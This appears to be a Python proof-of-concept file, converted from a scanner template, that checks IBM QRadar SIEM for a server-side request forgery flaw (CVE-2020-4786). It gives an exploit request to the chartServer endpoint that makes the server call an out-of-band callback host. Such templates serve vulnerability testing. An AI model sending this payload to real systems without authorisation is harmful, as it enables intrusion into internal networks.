# -*- coding: utf-8 -*-
# POC: IBM QRadar SIEM (CVE-2020-4786)  [severity: medium]
# 源文件: 58 - T23.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'IBM-QRadar-SIEM-CVE-2020-4786',
 'info': {'name': 'IBM QRadar SIEM (CVE-2020-4786)',
          'author': 'hacktifycs',
          'severity': 'medium',
          'description': 'Attacker is able to acheive SSRF in the vulnerable version of IBM QRadar '
                         'SIEM by exploiting (CVE-2020-4786)',
          'reference': 'unknown',
          'tags': 'siem,ibm,qradar,ssrf,oob'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/console/chartServer?output=image&data=https://{{interactsh-url}}/'],
               'matchers': [{'type': 'word', 'part': 'interactsh_protocol', 'words': ['http']}]}]}
